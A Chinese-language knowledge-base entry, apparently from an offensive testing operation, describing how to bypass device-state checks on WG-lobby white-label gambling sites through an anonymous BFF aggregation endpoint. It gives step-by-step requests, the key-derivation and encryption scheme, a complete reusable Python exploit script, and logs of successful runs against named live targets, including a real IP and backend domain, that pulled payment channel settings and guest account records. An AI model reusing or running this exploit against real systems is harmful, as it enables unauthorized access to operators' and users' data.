# /hall/api/gohal/bffApi 匿名任意 route 代调（绕过 410099 设备态）

## 一、原理与前提

WG-lobby 系白标站前端所有业务请求都走一个 BFF 聚合入口 `/hall/api/gohal/bffApi`：

- 请求体为「加密信封」：`data[]` 数组里每个元素带 `route` / `params`，由 BFF 逐个转发到 `/api/...` 业务接口。
- 信封密钥由**匿名可取的 staticToken** 派生：`key = md5(token + md5hex(token))[2:18]`，IV 固定 `5421698523412578`，AES-128-CBC。
- BFF 只验密文能否解开（等价于验 staticToken），**不校验登录态、不校验设备态**。

于是：同一 route 直连会被网关统一拦成 `410099 The current device has been logged out`，但塞进 BFF 的 `data[]` 里就会被服务端代调并返回真实业务数据 —— 设备态闸门被整体旁路。

前置条件：
1. 目标 `/hall` 前缀可达（源站 IP 直连或解析出的落地域名均可）；
2. 一个 `siteCode`（白标站编号，从任意页面请求头/JS 配置里拿）；
3. 无需账号、Cookie、token 之外任何凭据。

## 二、复现步骤

### 1) 匿名取 staticToken

```http
GET /hall/api/gohal/getSysInfo?now=1&os_type=2 HTTP/1.1
Host: <TARGET>
siteCode: <SITE_CODE>
domain: <落地域名>            # 可选

→ {"code":1,"data":{"token":"<STATIC_TOKEN>","auto_visitor_login_web":1, ...}}
```

### 2) 派生密钥

```python
key = md5(token + md5hex(token)).hexdigest()[2:18]   # 16 字节 ASCII
# 例：token="<STATIC_TOKEN>" → key="<DERIVED_KEY_16>"
```

### 3) 构造加密信封（请求：ZeroPadding）

明文结构（字段固定，`scene` 用 `homeFirstLoad` 即可）：

```json
{
  "scene": "homeFirstLoad",
  "requestId": "<uuid4>",
  "header": null,
  "data": [
    {"id": "sub-req-1", "route": "/api/finance/setting", "params": {}, "header": null},
    {"id": "sub-req-2", "route": "/api/lobby/finance/getSiteCurrencyExchangeRateForOss", "params": {}, "header": null}
  ]
}
```

```
body = base64( AES-128-CBC( ZeroPadding, iv="5421698523412578", key ) )
```

> 请求侧是 ZeroPadding，响应侧剥 PKCS7 —— 两边不一致，踩过坑的记一下。

### 4) 发包

```http
POST /hall/api/gohal/bffApi HTTP/1.1
Host: <TARGET>
Content-Type: text/plain
x-data-mode: chipher
siteCode: <SITE_CODE>
token: <STATIC_TOKEN>
language: zh-CN
currency: USDT
platformType: 5

<上一步的 base64 密文>
```

### 5) 解响应

响应是 `text/plain` 的 base64 密文，用同一 key / IV 解密后剥 PKCS7：

```json
{"code":1,"msg":"返回成功","data":{"data":[
  {"route":"/api/finance/setting","code":1,"result":{"paymentMode":0,"rechargePageShowMode":0, ...}},
  {"route":"/api/lobby/finance/getSiteCurrencyExchangeRateForOss","code":1,"result":{ ... }},
  {"route":"/api/active/getDefaultAddress","code":1,"result":{ ... }},
  {"route":"/api/member/vipInfoV2","code":1,"result":{ ... }}
]}}
```

### 6) 判据与阴性对照

- `code=1` + `result` 有业务数据 → 任意 route 代调成立。
- `code=0`（操作失败）也**是成功信号**：说明 route 已被转发执行，只是参数/会话不足；不要当成"接口不存在"。
- 阴性对照（必做）：同一 route 直连

```http
GET /hall/api/finance/pay/getPayChannel HTTP/1.1
Host: <TARGET>
siteCode: <SITE_CODE>

→ {"err_code":410099,"msg":"The current device has been logged out, please log in again"}
```

直连 410099、经 BFF 能拿到 code=1/0 → 旁路成立。

## 三、可复用脚本

```python
#!/usr/bin/env python3
# /hall/api/gohal/bffApi 匿名批量代调 /api 业务接口
# 用法: python3 bff_api_aggregate.py https://HOST <SITE_CODE> /api/finance/setting /api/member/vipInfoV2 ...
import sys, json, uuid, base64, hashlib, ssl, urllib.request
from Crypto.Cipher import AES

HOST   = sys.argv[1].rstrip("/")
SITE   = sys.argv[2]
ROUTES = sys.argv[3:] or ["/api/finance/setting"]
IV     = b"5421698523412578"
CTX    = ssl._create_unverified_context()      # 目标常为自签 / IP 直连

def http(path, method="GET", data=None, hdrs=None):
    req = urllib.request.Request(HOST + path, data=data, method=method)
    base = {"siteCode": SITE, "language": "zh-CN",
            "currency": "USDT", "platformType": "5"}
    base.update(hdrs or {})
    for k, v in base.items():
        req.add_header(k, v)
    with urllib.request.urlopen(req, context=CTX, timeout=20) as r:
        return r.status, r.headers.get("content-type", ""), r.read()

def derive_key(tok):
    inner = hashlib.md5(tok.encode()).hexdigest()
    return hashlib.md5((tok + inner).encode()).hexdigest()[2:18]

def encrypt(plain, key):                       # 请求侧 ZeroPadding
    n = (-len(plain)) % 16
    return base64.b64encode(
        AES.new(key.encode(), AES.MODE_CBC, IV).encrypt(plain + b"\x00" * n)
    ).decode()

def decrypt(b64, key):                         # 响应侧 PKCS7，兜底剥 \x00
    raw = AES.new(key.encode(), AES.MODE_CBC, IV).decrypt(base64.b64decode(b64))
    n = raw[-1]
    if 1 <= n <= 16 and raw[-n:] == bytes([n]) * n:
        return raw[:-n]
    return raw.rstrip(b"\x00")

# 1) 匿名取 staticToken
_, _, raw = http("/hall/api/gohal/getSysInfo?now=1&os_type=2")
tok = json.loads(raw)["data"]["token"]
key = derive_key(tok)
print("[*] token=%s key=%s" % (tok, key))

# 2) 批量 20 条/次（>20 服务端不返回密文）
for i in range(0, len(ROUTES), 20):
    chunk = ROUTES[i:i + 20]
    payload = {
        "scene": "homeFirstLoad",
        "requestId": str(uuid.uuid4()),
        "header": None,
        "data": [{"id": "sub-req-%d" % (j + 1), "route": r,
                  "params": {}, "header": None} for j, r in enumerate(chunk)],
    }
    body = encrypt(json.dumps(payload, separators=(",", ":")).encode(), key).encode()
    st, ct, resp = http("/hall/api/gohal/bffApi", "POST", body, {
        "Content-Type": "text/plain",
        "x-data-mode": "chipher",
        "token": tok,
    })
    try:
        out = json.loads(decrypt(resp.decode(), key))
    except Exception as e:
        print("[!] 解密失败(%s)：批次>20 / key 错 / 响应非密文。头 120B: %r"
              % (e, resp[:120]))
        continue
    for item in out.get("data", {}).get("data", []):
        print("[%s] %s %s" % (item.get("code"), item.get("route"),
              json.dumps(item.get("result"), ensure_ascii=False)[:300]))
```

## 四、常见失败原因

| 现象 | 原因 |
|---|---|
| 解密出乱码 / 服务端 500 | key 派生错：切片必须是 `[2:18]`，且是 `md5(token + md5hex(token))`，不是 `md5(token)` |
| getSysInfo 拿不到 token 或 token 换了站点数据 | `siteCode` 头缺失/写错；白标站按 siteCode 隔离 |
| 响应不是 base64 密文 | 单批 route 数量 >20，拆成 20 条/批 |
| 请求体报解析异常 | 请求用了 PKCS7 填充；这里必须 ZeroPadding（响应才是 PKCS7） |
| 所有 route 都 `code=0` | 说明转发成功但业务参数不对，仍可判定 BFF 旁路成立；补 params 再试 |
| 直接 curl 业务接口全 410099 | 正常，这就是本条要绕的闸门；必须走 BFF 入口对比 |

## 五、关联条目

- kb id=4 `wg-lobby-游客-token-数据面拖库-getsysinfo-取-token-chipher-重放-响应解密-接口普查翻页`：同框架，直连任意 POST 接口 + chipher 重放的做法与 route 清单提取法可复用。
- kb id=561 `sitecode3316-hall-finance-paytypev4-signkey-unauth`：同一目标 siteCode 3316 的 `/hall/api/finance/*` 未授权读支付配置，可作为 BFF 取到数据后的下游利用补充。

## 六、多租户实测记录

### siteCode 3316（task#5，2026-11-08）

落地域 ada333.da333.vip / 源站 153.43.178.161。匿名 getSysInfo 取 token 成功；`/api/finance/setting`、`/api/lobby/finance/getSiteCurrencyExchangeRateForOss` 经 BFF 均 code=1；20 条/次批量共 39 条 code=1、410 条 code=0；直连对照返回 410099。

### siteCode 1579（task#14，2026-11-10）

- 真实后端 API 域：`7g61g-h8sg1-6sg9s2.sdwuydnykgbertfgyhdjs.com`（由前端 `/cocos/config_data.json` base64 密文解出，siteCode=1579）。
- 匿名 `GET /hall/api/gohal/getSysInfo?now=1&os_type=2`（头 siteCode:1579、domain:<HOST>、platformType:5、language:zh-CN、currency:USDT）→ `{"code":1,...,"data":{"token":"<STATIC_TOKEN>","auto_visitor_login":1,...}}`。
- key = `md5(token + md5hex(token))[2:18]`（16 字节），IV=`5421698523412578`，AES-128-CBC + ZeroPadding 信封，POST `/hall/api/gohal/bffApi`（`x-data-mode: chipher`、`token` 头、`Content-Type: text/plain`）。
- 165 条 `/api` route 全量代调：**7 条 code=1、157 条 code=0**（后者即已转发执行、参数不足）。
- code=1 命中示例：
  - `/api/finance/setting` → 财务/资金设置；
  - `/api/finance/pay/payTypeSetting` → `payTypeList`，含 `payTypeId:120093` / `payTypeName:"客服代充"` 等支付通道；
  - `/api/active/getDefaultAddress` → guest 账户记录（`userIdx` 类标识）。
- 阴性对照：直连 `GET /hall/api/finance/setting`（同一 siteCode 头）→ `{"code":-1,"err_code":410099,"msg":"The current device has been logged out, please log in again"}`；同一 route 经 BFF 却 code=1 → 设备态闸门被绕过的直接证据。
- 产物：`/opt/artex/data/tasks/14/i27196/{bff.py,bff2.py,sweep.txt,evidence_bff.txt,idor_items.json}`。